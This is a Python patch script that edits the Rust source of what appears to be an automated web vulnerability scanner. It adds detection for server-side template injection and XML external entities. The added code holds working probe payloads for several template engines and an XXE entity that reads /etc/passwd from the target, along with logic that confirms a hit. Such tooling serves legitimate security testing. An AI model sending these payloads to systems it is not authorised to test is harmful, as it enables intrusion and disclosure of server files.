from pathlib import Path
p = Path('dany/src/main.rs')
s = p.read_text()

old_enum = 'enum VerificationClass { Bola, AuthBypass, MassAssignment, OpenRedirect, Upload, ReverseShell, Xss, Sqli, Ssrf, InfoLeak, OtpReplay, Csrf, Race, Other }'
new_enum = 'enum VerificationClass { Bola, AuthBypass, MassAssignment, OpenRedirect, Upload, ReverseShell, Xss, Sqli, Ssrf, InfoLeak, OtpReplay, Csrf, Race, Ssti, Xxe, Other }'
assert old_enum in s, 'enum anchor not found'
s = s.replace(old_enum, new_enum, 1)

old_ct = '        VerificationClass::Race => Some("race"),\n        _ => None,'
new_ct = '        VerificationClass::Race => Some("race"),\n        VerificationClass::Ssti => Some("ssti"),\n        VerificationClass::Xxe => Some("xxe"),\n        _ => None,'
assert old_ct in s, 'class_tag anchor not found'
s = s.replace(old_ct, new_ct, 1)

old_vc = '            VerificationClass::Race=>self.verify_race(path)?,\n            VerificationClass::Other=>self.verify_other(path)?,'
new_vc = '            VerificationClass::Race=>self.verify_race(path)?,\n            VerificationClass::Ssti=>self.verify_ssti(path)?,\n            VerificationClass::Xxe=>self.verify_xxe(path)?,\n            VerificationClass::Other=>self.verify_other(path)?,'
assert old_vc in s, 'verify_class anchor not found'
s = s.replace(old_vc, new_vc, 1)

old_esc = '            VerificationClass::Race=>(CapabilityKind::WriteObject,format!("double effect at {}",path)),\n            VerificationClass::Other=>(CapabilityKind::ReadObject,format!("object at {}",path)),'
new_esc = '            VerificationClass::Race=>(CapabilityKind::WriteObject,format!("double effect at {}",path)),\n            VerificationClass::Ssti=>(CapabilityKind::CodeExec,format!("template code execution at {}",path)),\n            VerificationClass::Xxe=>(CapabilityKind::FileRead,format!("file read via XXE at {}",path)),\n            VerificationClass::Other=>(CapabilityKind::ReadObject,format!("object at {}",path)),'
assert old_esc in s, 'escalate anchor not found'
s = s.replace(old_esc, new_esc, 1)

# Severity: add Ssti/Xxe => High before Other
old_sev = '            Self::Race => Severity::High,\n            Self::Other => Severity::Low,'
new_sev = '            Self::Race => Severity::High,\n            Self::Ssti => Severity::High,\n            Self::Xxe => Severity::High,\n            Self::Other => Severity::Low,'
assert old_sev in s, 'severity anchor not found'
s = s.replace(old_sev, new_sev, 1)

anchor = '    fn verify_other(&self,path:&str)->Result<(String,String,String,String,String,VerificationResult,String)>{'
assert anchor in s, 'verify_other anchor not found'
verifiers = r'''    fn verify_ssti(&self,path:&str)->Result<(String,String,String,String,String,VerificationResult,String)>{
        let base=path.split('?').next().unwrap_or(path);
        let baseline=self.dispatch_get(base,None)?;
        // Multiple template engine payloads; each paired with an unlikely-to-collide expected output.
        // Confirm only if the computed value appears and was not in the baseline (filters reflection & coincidence).
        let payloads: &[(&str, &str, &str)] = &[
            ("jinja-string-repeat", "{{7*'7'}}", "7777777"),
            ("jinja-numeric", "{{7*7*7*7}}", "2401"),
            ("freemarker", "${7*7*7*7}", "2401"),
            ("erb", "<%= 7*7*7*7 %>", "2401"),
            ("velocity", "#set($x=7*7*7*7)$x", "2401"),
        ];
        let mut hits:Vec<String>=Vec::new();
        for (label, payload, expected) in payloads {
            let test_path = format!("{}?q={}", base, url_escape(payload));
            if let Ok(resp) = self.dispatch_get(&test_path, None) {
                if resp.status==200 && resp.body.contains(expected) && !baseline.body.contains(expected) {
                    hits.push(format!("{} → {}", label, expected));
                }
            }
        }
        let confirmed = !hits.is_empty();
        let result = if confirmed { VerificationResult::Confirmed } else { VerificationResult::Inconclusive };
        let detail = if confirmed {
            format!("SSTI payloads evaluated: {}", hits.join("; "))
        } else {
            format!("No SSTI payload produced a computed value absent from baseline (baseline HTTP {})", baseline.status)
        };
        Ok((
            format!("GET {} baseline", base),
            format!("GET {} with template payload", base),
            format!("GET {} without payload", base),
            base.to_owned(),
            "template expression evaluation".into(),
            result,
            detail
        ))
    }
    fn verify_xxe(&self,path:&str)->Result<(String,String,String,String,String,VerificationResult,String)>{
        let m=self.manifest()?;
        if !m.mode.allows_active_probing() {
            return Ok((
                format!("POST {} (skipped: mode does not allow active probing)",path),
                "N/A".into(), "N/A".into(), path.to_owned(), "mutation scope".into(),
                VerificationResult::Blocked,
                "xxe test skipped: mode does not allow active probing".into()
            ));
        }
        let alias=self.get_principal_alias("")?;
        let baseline_xml = r#"<?xml version="1.0" encoding="UTF-8"?><data>hello</data>"#;
        let baseline = self.dispatch("POST", path, alias.as_deref(), None, Some(baseline_xml), Some("application/xml"))?;
        if !matches!(baseline.status,200|201|204) {
            // Try text/xml as baseline content type
            let baseline2 = self.dispatch("POST", path, alias.as_deref(), None, Some(baseline_xml), Some("text/xml"))?;
            if !matches!(baseline2.status,200|201|204) {
                return Ok((
                    format!("POST {} baseline XML (application/xml -> HTTP {})",path,baseline.status),
                    format!("POST {} XXE payload (text/xml also HTTP {})",path,baseline2.status),
                    "N/A".into(),
                    path.to_owned(),
                    "XML endpoint acceptance".into(),
                    VerificationResult::Inconclusive,
                    format!("Endpoint did not accept benign XML (application/xml -> HTTP {}, text/xml -> HTTP {}); may not be XML-capable",baseline.status,baseline2.status)
                ));
            }
        }
        let xxe_xml = r#"<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><data>&xxe;</data>"#;
        let mut xxe_resp_opt: Option<(String, DispatchObservation)> = None;
        for ct in ["application/xml", "text/xml"] {
            if let Ok(r) = self.dispatch("POST", path, alias.as_deref(), None, Some(xxe_xml), Some(ct)) {
                if matches!(r.status,200|201|204) {
                    xxe_resp_opt = Some((ct.to_string(), r));
                    break;
                }
            }
        }
        let Some((ct_used, xxe_resp)) = xxe_resp_opt else {
            return Ok((
                format!("POST {} baseline XML",path),
                format!("POST {} XXE payload (neither content type accepted)",path),
                "N/A".into(),
                path.to_owned(),
                "XXE expansion".into(),
                VerificationResult::Inconclusive,
                "XXE payload was not accepted by endpoint".into()
            ));
        };
        let leaked = xxe_resp.body.contains("root:x:0:0") && !baseline.body.contains("root:x:0:0");
        let confirmed = leaked;
        let result = if confirmed { VerificationResult::Confirmed } else { VerificationResult::Inconclusive };
        let detail = if confirmed {
            format!("XXE via {} -> HTTP {} bytes={}; response contained /etc/passwd marker root:x:0:0 (absent from benign XML baseline)", ct_used, xxe_resp.status, xxe_resp.bytes_read)
        } else {
            format!("XXE via {} -> HTTP {} bytes={}; response did NOT contain /etc/passwd marker root:x:0:0 (baseline had it={})", ct_used, xxe_resp.status, xxe_resp.bytes_read, baseline.body.contains("root:x:0:0"))
        };
        Ok((
            format!("POST {} baseline benign XML",path),
            format!("POST {} XXE payload {}",path,ct_used),
            format!("POST {} benign XML control",path),
            path.to_owned(),
            "XML external entity expansion of file:///etc/passwd".into(),
            result,
            detail
        ))
    }
'''
s = s.replace(anchor, verifiers + anchor, 1)

# Hunt arms
old_arm = '''                    VerificationClass::Race=>{
                        if std::env::var("DANY_RACE_BODY").ok().filter(|b|!b.trim().is_empty()).is_none() {
                            println!("hunt: skip Race on {route}: DANY_RACE_BODY not set");
                            continue;
                        }
                        let claim=format!("Race condition at {route}: concurrent POSTs on a once-only endpoint yield >1 success");
                        self.hypothesize_core(claim,vec![eid.clone()],vec![],75,"Second sequential POST is also 2xx (endpoint idempotent)".into(),
                            "attacker".into(),route.clone(),"POST".into(),"class:race".into(),"only one POST succeeds".into(),
                            "multiple concurrent POSTs succeed".into(),"only one POST succeeds".into(),
                            "verify_class race".into(),"mutation".into(),vec![],Some("write_object".into()),None)?;
                        created+=1;
                    }
                    _=>{}'''
new_arm = '''                    VerificationClass::Race=>{
                        if std::env::var("DANY_RACE_BODY").ok().filter(|b|!b.trim().is_empty()).is_none() {
                            println!("hunt: skip Race on {route}: DANY_RACE_BODY not set");
                            continue;
                        }
                        let claim=format!("Race condition at {route}: concurrent POSTs on a once-only endpoint yield >1 success");
                        self.hypothesize_core(claim,vec![eid.clone()],vec![],75,"Second sequential POST is also 2xx (endpoint idempotent)".into(),
                            "attacker".into(),route.clone(),"POST".into(),"class:race".into(),"only one POST succeeds".into(),
                            "multiple concurrent POSTs succeed".into(),"only one POST succeeds".into(),
                            "verify_class race".into(),"mutation".into(),vec![],Some("write_object".into()),None)?;
                        created+=1;
                    }
                    VerificationClass::Ssti=>{
                        let claim=format!("SSTI at {route}: template expression payload evaluates to computed value absent from baseline");
                        self.hypothesize_core(claim,vec![eid.clone()],vec![],70,"Template payloads are reflected raw without evaluation".into(),
                            "attacker".into(),route.clone(),"GET".into(),"class:ssti".into(),"template payloads stay inert".into(),
                            "7*7*7*7 evaluates to 2401 in response".into(),"payload reflected raw".into(),
                            "verify_class ssti".into(),"read_only".into(),vec![],Some("code_exec".into()),None)?;
                        created+=1;
                    }
                    VerificationClass::Xxe=>{
                        let claim=format!("XXE at {route}: XML entity expands to read file:///etc/passwd content");
                        self.hypothesize_core(claim,vec![eid.clone()],vec![],70,"XML parser rejects external entities or response does not reflect them".into(),
                            "attacker".into(),route.clone(),"POST".into(),"class:xxe".into(),"XML entities do not expand to file content".into(),
                            "root:x:0:0 appears in XXE response but not benign baseline".into(),"no passwd marker leak".into(),
                            "verify_class xxe".into(),"mutation".into(),vec![],Some("file_read".into()),None)?;
                        created+=1;
                    }
                    _=>{}'''
assert old_arm in s, 'hunt race arm anchor not found'
s = s.replace(old_arm, new_arm, 1)

# Unit test for class_tag
test_anchor = '    #[test]\n    fn race_requires_body_env_var_before_dispatching() {'
assert test_anchor in s, 'race test anchor not found'
new_test = '''    #[test]
    fn class_tag_recognizes_ssti_and_xxe() {
        assert_eq!(class_tag(VerificationClass::Ssti), Some("ssti"));
        assert_eq!(class_tag(VerificationClass::Xxe), Some("xxe"));
        assert_eq!(invariant_class("class:ssti"), Some("ssti"));
        assert_eq!(invariant_class("chain:xxe"), Some("xxe"));
    }
'''
s = s.replace(test_anchor, new_test + test_anchor, 1)

p.write_text(s)
print('patched 13a: Ssti + Xxe variants + class_tag + verifiers + hunt arms + escalate mappings + severity + unit test')
